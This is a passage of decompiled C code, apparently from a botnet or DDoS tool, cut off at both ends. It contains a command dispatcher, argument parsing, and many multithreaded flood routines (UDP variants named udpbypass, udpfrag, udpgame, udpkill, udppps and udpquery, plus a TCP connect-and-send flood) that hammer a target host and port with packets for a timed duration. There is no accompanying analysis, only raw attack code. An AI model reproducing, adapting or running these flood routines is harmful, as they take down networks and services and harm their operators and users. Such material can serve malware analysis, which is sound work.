    *(undefined4 *)(param_3 + 6) = 0;
    *param_3 = 2;
    iVar1 = inet_pton(2,param_1,param_3 + 2);
    if (iVar1 == 1) {
      return __fd;
    }
    phVar2 = gethostbyname(param_1);
    if (phVar2 != (hostent *)0x0) {
      *(undefined4 *)(param_3 + 2) = *(undefined4 *)*phVar2->h_addr_list;
      return __fd;
    }
    close(__fd);
  }
  return -1;
}

// ---- tcp_socket_to @ 00011bbc ----

int tcp_socket_to(char *param_1,uint param_2,int param_3)

{
  int __fd;
  int iVar1;
  hostent *phVar2;
  undefined4 local_3c;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  sockaddr local_28;
  
  __fd = socket(2,1,0);
  if (__fd < 0) {
    return -1;
  }
  local_28.sa_data._0_2_ = (ushort)((param_2 & 0xff) << 8) | (ushort)(param_2 >> 8) & 0xff;
  local_28.sa_family = 2;
  local_28.sa_data[2] = '\0';
  local_28.sa_data[3] = '\0';
  local_28.sa_data[4] = '\0';
  local_28.sa_data[5] = '\0';
  local_28.sa_data[6] = '\0';
  local_28.sa_data[7] = '\0';
  local_28.sa_data[8] = '\0';
  local_28.sa_data[9] = '\0';
  local_28.sa_data[10] = '\0';
  local_28.sa_data[0xb] = '\0';
  local_28.sa_data[0xc] = '\0';
  local_28.sa_data[0xd] = '\0';
  iVar1 = inet_pton(2,param_1,local_28.sa_data + 2);
  if (iVar1 != 1) {
    phVar2 = gethostbyname(param_1);
    if (phVar2 == (hostent *)0x0) goto LAB_00011c78;
    local_28.sa_data._2_4_ = *(undefined4 *)*phVar2->h_addr_list;
  }
  local_38 = param_3 / 1000;
  local_34 = local_38 >> 0x1f;
  local_30 = (param_3 % 1000) * 1000;
  local_2c = local_30 >> 0x1f;
  __setsockopt64(__fd,1,0x43,&local_38,0x10);
  __setsockopt64(__fd,1,0x42,&local_38,0x10);
  local_3c = 1;
  __setsockopt64(__fd,6,1,&local_3c,4);
  iVar1 = connect(__fd,&local_28,0x10);
  if (-1 < iVar1) {
    return __fd;
  }
LAB_00011c78:
  close(__fd);
  return -1;
}

// ---- send_all_fd @ 00011c84 ----

undefined4 send_all_fd(int param_1,int param_2,uint param_3)

{
  ssize_t sVar1;
  uint uVar2;
  
  if (param_3 == 0) {
    return 0;
  }
  uVar2 = 0;
  do {
    sVar1 = send(param_1,(void *)(param_2 + uVar2),param_3 - uVar2,0x4000);
    if (sVar1 < 1) {
      return 0xffffffff;
    }
    uVar2 = uVar2 + sVar1;
  } while (uVar2 < param_3);
  return 0;
}

// ---- args_parse @ 00011cb8 ----

undefined4 args_parse(char *param_1,undefined4 *param_2,byte *param_3,size_t param_4)

{
  size_t sVar1;
  char *pcVar2;
  __int32_t **pp_Var3;
  undefined4 uVar4;
  byte *pbVar5;
  char *__delim;
  int iVar6;
  char **ppcVar7;
  uint uVar8;
  char *local_ac;
  char *local_a8 [4];
  char *local_98;
  
  if (*param_1 == '\t' || *param_1 == ' ') {
    do {
      param_1 = param_1 + 1;
    } while (*param_1 == '\t' || *param_1 == ' ');
  }
  sVar1 = strlen(param_1);
  if (sVar1 != 0) {
    pbVar5 = (byte *)(param_1 + sVar1);
    do {
      pbVar5 = pbVar5 + -1;
      sVar1 = sVar1 - 1;
      uVar8 = *pbVar5 - 10 & 0xff;
      if ((0x16 < uVar8) || ((0x400009U >> uVar8 & 1) == 0)) {
        pcVar2 = strdup(param_1);
        param_2[4] = pcVar2;
        if (pcVar2 == (char *)0x0) {
          return 0xffffffff;
        }
        __delim = (char *)(DAT_00011de8 + 0x11d34);
        iVar6 = 0;
        local_ac = (char *)0x0;
        pcVar2 = strtok_r(param_1,__delim,&local_ac);
        ppcVar7 = &local_ac;
        if (pcVar2 != (char *)0x0) {
          do {
            ppcVar7[1] = pcVar2;
            iVar6 = iVar6 + 1;
            pcVar2 = strtok_r((char *)0x0,__delim,&local_ac);
            ppcVar7 = ppcVar7 + 1;
          } while (pcVar2 != (char *)0x0 && iVar6 != 0x20);
          if (3 < iVar6) {
            snprintf((char *)param_3,param_4,(char *)(DAT_00011dec + 0x11d78),local_a8[0]);
            uVar8 = (uint)*param_3;
            if (uVar8 != 0) {
              pp_Var3 = __ctype_toupper_loc();
              do {
                *param_3 = (byte)(*pp_Var3)[uVar8];
                param_3 = param_3 + 1;
                uVar8 = (uint)*param_3;
              } while (uVar8 != 0);
            }
            pcVar2 = strdup(local_a8[1]);
            *param_2 = pcVar2;
            uVar4 = __isoc23_strtol(local_a8[2],0,10);
            param_2[1] = uVar4;
            uVar4 = __isoc23_strtol(local_a8[3],0,10);
            param_2[2] = uVar4;
            if (iVar6 == 4) {
              pcVar2 = strdup((char *)(DAT_00011df0 + 0x11dd0));
            }
            else {
              pcVar2 = strdup(local_98);
            }
            param_2[3] = pcVar2;
            return 0;
          }
        }
        free((void *)param_2[4]);
        param_2[4] = 0;
        return 0xffffffff;
      }
      *pbVar5 = 0;
    } while (sVar1 != 0);
  }
  return 0xffffffff;
}

// ---- registry_dispatch @ 00011df4 ----

undefined4 registry_dispatch(char *param_1,undefined4 param_2)

{
  char *__s1;
  int iVar1;
  undefined4 uVar2;
  int *piVar3;
  
  piVar3 = (int *)(DAT_00011e24 + 0x11e02);
  __s1 = (char *)(DAT_00011e28 + 0x11e04);
  do {
    iVar1 = strcmp(__s1,param_1);
    if (iVar1 == 0) {
      uVar2 = (*(code *)piVar3[1])(param_2);
      return uVar2;
    }
    piVar3 = piVar3 + 2;
    __s1 = (char *)*piVar3;
  } while (__s1 != (char *)0x0);
  return 0xffffffff;
}

// ---- worker @ 00011e2c ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  undefined8 uVar6;
  sockaddr sStack_438;
  undefined1 auStack_428 [1028];
  
  param_1 = (undefined4 *)*param_1;
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_438);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar5 = (uint)lVar1;
    uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
    uVar6 = now_ms();
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar4 = 0x10;
        fill_random(auStack_428,0x400);
        do {
          sendto(__fd,auStack_428,0x400,0,&sStack_438,0x10);
          iVar4 = iVar4 + -1;
        } while (iVar4 != 0);
        safe_pause_us(500);
        uVar6 = now_ms();
        uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
      } while (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_udp @ 00011ebc ----

undefined4 method_udp(undefined4 param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  undefined4 local_34;
  pthread_t apStack_30 [4];
  
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00011f14 + 0x11ee0);
    ppVar2 = apStack_30;
    iVar4 = 0;
    local_34 = param_1;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,&local_34);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00011f18 ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  size_t __n;
  uint uVar6;
  undefined8 uVar7;
  sockaddr sStack_4e8;
  undefined1 auStack_4d8 [1204];
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_4e8);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar6 = (uint)lVar1;
    uVar3 = (uint)((ulonglong)lVar1 >> 0x20);
    uVar7 = now_ms();
    uVar4 = (uint)((ulonglong)uVar7 >> 0x20);
    if (uVar4 <= uVar3 && (uint)(uVar6 <= (uint)uVar7) <= uVar4 - uVar3) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar2 = rand();
        iVar5 = 0x18;
        __n = iVar2 % 0x3b0 + 0x100;
        fill_random(auStack_4d8,__n);
        do {
          sendto(__fd,auStack_4d8,__n,0,&sStack_4e8,0x10);
          iVar5 = iVar5 + -1;
        } while (iVar5 != 0);
        safe_pause_us(400);
        uVar7 = now_ms();
        uVar4 = (uint)((ulonglong)uVar7 >> 0x20);
      } while (uVar4 <= uVar3 && (uint)(uVar6 <= (uint)uVar7) <= uVar4 - uVar3);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_udpbypass @ 00011fdc ----

undefined4 method_udpbypass(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_0001202c + 0x11ffc);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00012030 ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  undefined8 uVar6;
  sockaddr sStack_58;
  undefined1 auStack_48 [36];
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_58);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar5 = (uint)lVar1;
    uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
    uVar6 = now_ms();
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar4 = 0x40;
        fill_random(auStack_48,0x20);
        do {
          sendto(__fd,auStack_48,0x20,0,&sStack_58,0x10);
          iVar4 = iVar4 + -1;
        } while (iVar4 != 0);
        safe_pause_us(10);
        uVar6 = now_ms();
        uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
      } while (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_udpfrag @ 000120b4 ----

undefined4 method_udpfrag(void *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  pthread_t *ppVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t pStack_64;
  pthread_t local_60 [17];
  
  ppVar4 = local_60;
  iVar1 = workers_for(0x10);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00012108 + 0x120d2);
    iVar3 = 0;
    do {
      iVar2 = iVar3;
      iVar3 = iVar2 + 1;
      pthread_create(ppVar4,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar4 = ppVar4 + 1;
    } while (iVar1 != iVar3);
    ppVar4 = &pStack_64;
    iVar1 = 0;
    do {
      ppVar4 = ppVar4 + 1;
      pthread_join(*ppVar4,(void **)0x0);
      bVar5 = iVar2 != iVar1;
      iVar1 = iVar1 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 0001210c ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  size_t __n;
  uint uVar6;
  undefined8 uVar7;
  sockaddr sStack_838;
  undefined1 auStack_828 [2052];
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_838);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar6 = (uint)lVar1;
    uVar3 = (uint)((ulonglong)lVar1 >> 0x20);
    iVar4 = DAT_000121b8 + 0x12146;
    uVar7 = now_ms();
    uVar2 = (uint)((ulonglong)uVar7 >> 0x20);
    if (uVar2 <= uVar3 && (uint)(uVar6 <= (uint)uVar7) <= uVar2 - uVar3) {
      do {
        if (*(int *)param_1[5] != 0) break;
        uVar2 = rand();
        iVar5 = 0x10;
        __n = *(size_t *)(iVar4 + (uVar2 & 3) * 4);
        fill_random(auStack_828,__n);
        do {
          sendto(__fd,auStack_828,__n,0,&sStack_838,0x10);
          iVar5 = iVar5 + -1;
        } while (iVar5 != 0);
        safe_pause_us(500);
        uVar7 = now_ms();
        uVar2 = (uint)((ulonglong)uVar7 >> 0x20);
      } while (uVar2 <= uVar3 && (uint)(uVar6 <= (uint)uVar7) <= uVar2 - uVar3);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_udpgame @ 000121bc ----

undefined4 method_udpgame(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_0001220c + 0x121dc);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00012210 ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  int *piVar5;
  int *piVar6;
  uint uVar8;
  int iVar9;
  undefined8 uVar10;
  sockaddr sStack_448;
  int local_438 [4];
  int aiStack_428 [257];
  int *piVar7;
  
  piVar5 = local_438;
  do {
    iVar2 = udp_socket_to(*param_1,param_1[1],&sStack_448);
    piVar6 = piVar5 + 1;
    *piVar5 = iVar2;
    piVar5 = piVar6;
  } while (piVar6 != aiStack_428);
  lVar1 = now_ms();
  lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
  uVar8 = (uint)lVar1;
  uVar3 = (uint)((ulonglong)lVar1 >> 0x20);
  uVar10 = now_ms();
  uVar4 = (uint)((ulonglong)uVar10 >> 0x20);
  piVar5 = local_438;
  if (uVar4 <= uVar3 && (uint)(uVar8 <= (uint)uVar10) <= uVar4 - uVar3) {
    do {
      piVar6 = local_438;
      if (*(int *)param_1[5] != 0) break;
      do {
        piVar7 = piVar6 + 1;
        iVar2 = *piVar6;
        if (-1 < iVar2) {
          iVar9 = 8;
          fill_random(aiStack_428,0x400);
          do {
            sendto(iVar2,aiStack_428,0x400,0,&sStack_448,0x10);
            iVar9 = iVar9 + -1;
          } while (iVar9 != 0);
        }
        piVar6 = piVar7;
      } while (piVar7 != aiStack_428);
      safe_pause_us(500);
      uVar10 = now_ms();
      uVar4 = (uint)((ulonglong)uVar10 >> 0x20);
    } while (uVar4 <= uVar3 && (uint)(uVar8 <= (uint)uVar10) <= uVar4 - uVar3);
  }
  do {
    piVar6 = piVar5 + 1;
    if (-1 < *piVar5) {
      close(*piVar5);
    }
    piVar5 = piVar6;
  } while (piVar6 != aiStack_428);
  return 0;
}

// ---- method_udpkill @ 000122d0 ----

undefined4 method_udpkill(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00012320 + 0x122f0);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 00012324 ----

undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  int __fd;
  uint uVar2;
  uint uVar3;
  int iVar4;
  void *__buf;
  uint uVar5;
  undefined8 uVar6;
  sockaddr sStack_38;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_38);
  if (-1 < __fd) {
    lVar1 = now_ms();
    lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
    uVar5 = (uint)lVar1;
    uVar2 = (uint)((ulonglong)lVar1 >> 0x20);
    __buf = (void *)(DAT_000123a4 + 0x12358);
    uVar6 = now_ms();
    uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
    if (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar4 = 0x20;
        do {
          sendto(__fd,__buf,0,0,&sStack_38,0x10);
          iVar4 = iVar4 + -1;
        } while (iVar4 != 0);
        safe_pause_us(500);
        uVar6 = now_ms();
        uVar3 = (uint)((ulonglong)uVar6 >> 0x20);
      } while (uVar3 <= uVar2 && (uint)(uVar5 <= (uint)uVar6) <= uVar3 - uVar2);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_udppps @ 000123a8 ----

undefined4 method_udppps(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_000123f8 + 0x123c8);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- worker @ 000123fc ----

undefined4 worker(undefined4 *param_1)

{
  uint uVar1;
  longlong lVar2;
  int __fd;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  byte *pbVar10;
  undefined8 uVar11;
  sockaddr sStack_5c;
  byte local_4c;
  byte local_4b [8];
  undefined4 local_43;
  undefined4 local_3f;
  undefined4 local_3b;
  undefined4 local_37;
  
  __fd = udp_socket_to(*param_1,param_1[1],&sStack_5c);
  if (-1 < __fd) {
    lVar2 = now_ms();
    lVar2 = (longlong)(int)param_1[2] * 1000 + lVar2;
    uVar9 = (uint)lVar2;
    uVar4 = (uint)((ulonglong)lVar2 >> 0x20);
    memset(local_4b,0,0x20);
    local_4c = 1;
    uVar11 = now_ms();
    uVar5 = (uint)((ulonglong)uVar11 >> 0x20);
    uVar7 = 0;
    pbVar10 = &local_4c;
    do {
      uVar3 = 0x20 - uVar7;
      uVar6 = uVar7 - 0x20;
      uVar1 = uVar7 & 0xff;
      uVar7 = uVar7 + 8;
      pbVar10 = pbVar10 + 1;
      *pbVar10 = (byte)((uint)uVar11 >> uVar1) | (byte)(uVar5 << (uVar3 & 0xff)) |
                 (byte)(uVar5 >> (uVar6 & 0xff));
    } while (uVar7 != 0x40);
    local_43 = *(undefined4 *)(DAT_000124d4 + 0x12478);
    local_3f = *(undefined4 *)(DAT_000124d4 + 0x1247c);
    local_3b = *(undefined4 *)(DAT_000124d4 + 0x12480);
    local_37 = *(undefined4 *)(DAT_000124d4 + 0x12484);
    uVar11 = now_ms();
    uVar5 = (uint)((ulonglong)uVar11 >> 0x20);
    if (uVar5 <= uVar4 && (uint)(uVar9 <= (uint)uVar11) <= uVar5 - uVar4) {
      do {
        if (*(int *)param_1[5] != 0) break;
        iVar8 = 0x40;
        do {
          sendto(__fd,&local_4c,0x21,0,&sStack_5c,0x10);
          iVar8 = iVar8 + -1;
        } while (iVar8 != 0);
        safe_pause_us(100);
        uVar11 = now_ms();
        uVar5 = (uint)((ulonglong)uVar11 >> 0x20);
      } while (uVar5 <= uVar4 && (uint)(uVar9 <= (uint)uVar11) <= uVar5 - uVar4);
    }
    close(__fd);
  }
  return 0;
}

// ---- method_udpquery @ 000124d8 ----

undefined4 method_udpquery(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_40 [8];
  
  ppVar2 = apStack_40;
  iVar1 = workers_for(8);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_0001252c + 0x124fa);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_40;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- tcp_flood @ 00012530 ----
undefined4 tcp_flood(undefined4 *param_1)

{
  longlong lVar1;
  undefined8 uVar2;
  int iVar3;
  hostent *phVar4;
  uint uVar5;
  pthread_t pVar6;
  uint uVar7;
  void *pvVar8;
  int iVar9;
  ssize_t sVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  undefined1 *puVar14;
  undefined8 uVar15;
  uint local_658 [3];
  undefined4 local_64c;
  undefined8 local_648;
  undefined8 local_640;
  sockaddr local_638;
  undefined1 auStack_628 [127];
  undefined1 uStack_5a9;
  undefined1 local_5a8 [1404];
  
  lVar1 = now_ms();
  lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
  uVar12 = (uint)lVar1;
  uVar11 = (uint)((ulonglong)lVar1 >> 0x20);
  local_638.sa_family = 2;
  local_638.sa_data._0_2_ =
       (ushort)((param_1[1] & 0xff) << 8) | (ushort)((uint)param_1[1] >> 8) & 0xff;
  local_638.sa_data[2] = '\0';
  local_638.sa_data[3] = '\0';
  local_638.sa_data[4] = '\0';
  local_638.sa_data[5] = '\0';
  local_638.sa_data[6] = '\0';
  local_638.sa_data[7] = '\0';
  local_638.sa_data[8] = '\0';
  local_638.sa_data[9] = '\0';
  local_638.sa_data[10] = '\0';
  local_638.sa_data[0xb] = '\0';
  local_638.sa_data[0xc] = '\0';
  local_638.sa_data[0xd] = '\0';
  iVar3 = inet_pton(2,(char *)*param_1,local_638.sa_data + 2);
  if (iVar3 != 1) {
    phVar4 = gethostbyname((char *)*param_1);
    if (phVar4 == (hostent *)0x0) {
      return 0;
    }
    local_638.sa_data._2_4_ = *(undefined4 *)*phVar4->h_addr_list;
  }
  uVar2 = DAT_00012708;
  uVar5 = __time64(0);
  pVar6 = pthread_self();
  local_658[0] = pVar6 ^ uVar5;
  uVar15 = now_ms();
  uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
  if (uVar5 <= uVar11 && (uint)(uVar12 <= (uint)uVar15) <= uVar5 - uVar11) {
    do {
      if (*(int *)param_1[5] != 0) {
        return 0;
      }
      iVar3 = 100;
      do {
        while( true ) {
          uVar15 = now_ms();
          uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
          if ((uVar11 < uVar5 || uVar5 - uVar11 < (uint)(uVar12 <= (uint)uVar15)) ||
             (iVar13 = *(int *)param_1[5], iVar13 != 0)) goto LAB_0001269a;
          uVar5 = socket(2,1,0);
          if ((int)uVar5 < 0) break;
          uVar7 = __fcntl_time64(uVar5,3,0);
          __fcntl_time64(uVar5,4,uVar7 | 0x800);
          local_658[1] = 1;
          __setsockopt64(uVar5,6,1,local_658 + 1,4);
          __setsockopt64(uVar5,6,0xc,local_658 + 1,4);
          connect(uVar5,&local_638,0x10);
          pvVar8 = memset(auStack_628,0,0x80);
          local_648 = uVar2;
          local_640 = uVar2;
          *(int *)((int)pvVar8 + ((int)uVar5 >> 5) * 4) = 1 << (uVar5 & 0x1f);
          iVar9 = __select64(uVar5 + 1,0,pvVar8,0,&local_648);
          if (0 < iVar9) {
            local_64c = 4;
            local_658[2] = iVar13;
            iVar13 = __getsockopt64(uVar5,1,4,local_658 + 2,&local_64c);
            if ((-1 < iVar13) && (local_658[2] == 0)) {
              puVar14 = &uStack_5a9;
              do {
                iVar13 = rand_r(local_658);
                puVar14 = puVar14 + 1;
                *puVar14 = (char)iVar13;
              } while (puVar14 != local_5a8 + 0x577);
              do {
                uVar15 = now_ms();
                uVar7 = (uint)((ulonglong)uVar15 >> 0x20);
                if ((uVar11 < uVar7 || uVar7 - uVar11 < (uint)(uVar12 <= (uint)uVar15)) ||
                   (*(int *)param_1[5] != 0)) break;
                sVar10 = send(uVar5,local_5a8,0x578,0x4000);
              } while (0 < sVar10);
            }
          }
          close(uVar5);
          iVar3 = iVar3 + -1;
          if (iVar3 == 0) goto LAB_0001269a;
        }
        iVar3 = iVar3 + -1;
      } while (iVar3 != 0);
LAB_0001269a:
      safe_pause_us(100);
      uVar15 = now_ms();
      uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
    } while (uVar5 <= uVar11 && (uint)(uVar12 <= (uint)uVar15) <= uVar5 - uVar11);
  }
  return 0;
}

// ---- method_tcp @ 00012710 ----

undefined4 method_tcp(void *param_1)

{
  int iVar1;
  pthread_t *__ptr;
  undefined4 uVar2;
  pthread_t *ppVar3;
  pthread_t *ppVar4;
  size_t __nmemb;
  pthread_t *ppVar5;
  __start_routine *__start_routine;
  
  iVar1 = sys_cpu_count();
  __nmemb = iVar1 * 2;
  if (0x1f < (int)__nmemb) {
    __nmemb = 0x20;
  }
  if ((int)__nmemb < 4) {
    __nmemb = 4;
  }
  __ptr = (pthread_t *)calloc(__nmemb,4);
  if (__ptr == (pthread_t *)0x0) {
    uVar2 = 0xffffffff;
  }
  else {
    __start_routine = (__start_routine *)(DAT_00012774 + 0x12744);
    ppVar3 = __ptr;
    do {
      ppVar4 = ppVar3 + 1;
      pthread_create(ppVar3,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar3 = ppVar4;
      ppVar5 = __ptr;
    } while (ppVar4 != __ptr + __nmemb);
    do {
      ppVar3 = ppVar5 + 1;
      pthread_join(*ppVar5,(void **)0x0);
      ppVar5 = ppVar3;
    } while (ppVar3 != __ptr + __nmemb);
    free(__ptr);
    uVar2 = 0;
  }
  return uVar2;
}

// ---- worker @ 00012778 ----
undefined4 worker(undefined4 *param_1)

{
  longlong lVar1;
  undefined8 uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  void *pvVar6;
  int iVar7;
  hostent *phVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  undefined8 uVar12;
  undefined4 local_dc;
  int local_d8 [2];
  undefined8 local_d0;
  undefined8 local_c8;
  sockaddr local_c0;
  int aiStack_b0 [33];
  
  lVar1 = now_ms();
  local_c0.sa_family = 2;
  lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
  uVar10 = (uint)lVar1;
  uVar9 = (uint)((ulonglong)lVar1 >> 0x20);
  local_c0.sa_data[2] = '\0';
  local_c0.sa_data[3] = '\0';
  local_c0.sa_data[4] = '\0';
  local_c0.sa_data[5] = '\0';
  local_c0.sa_data[6] = '\0';
  local_c0.sa_data[7] = '\0';
  local_c0.sa_data[8] = '\0';
  local_c0.sa_data[9] = '\0';
  local_c0.sa_data[10] = '\0';
  local_c0.sa_data[0xb] = '\0';
  local_c0.sa_data[0xc] = '\0';
  local_c0.sa_data[0xd] = '\0';
  local_c0.sa_data._0_2_ =
       (ushort)((param_1[1] & 0xff) << 8) | (ushort)((uint)param_1[1] >> 8) & 0xff;
  iVar3 = inet_pton(2,(char *)*param_1,local_c0.sa_data + 2);
  if (iVar3 != 1) {
    phVar8 = gethostbyname((char *)*param_1);
    if (phVar8 == (hostent *)0x0) {
      return 0;
    }
    local_c0.sa_data._2_4_ = *(undefined4 *)*phVar8->h_addr_list;
  }
  uVar12 = now_ms();
  uVar2 = DAT_000128f8;
  uVar4 = (uint)((ulonglong)uVar12 >> 0x20);
  if (uVar4 <= uVar9 && (uint)(uVar10 <= (uint)uVar12) <= uVar4 - uVar9) {
    do {
      if (*(int *)param_1[5] != 0) {
        return 0;
      }
      iVar3 = 100;
      do {
        while( true ) {
          uVar12 = now_ms();
          uVar4 = (uint)((ulonglong)uVar12 >> 0x20);
          if ((uVar9 < uVar4 || uVar4 - uVar9 < (uint)(uVar10 <= (uint)uVar12)) ||
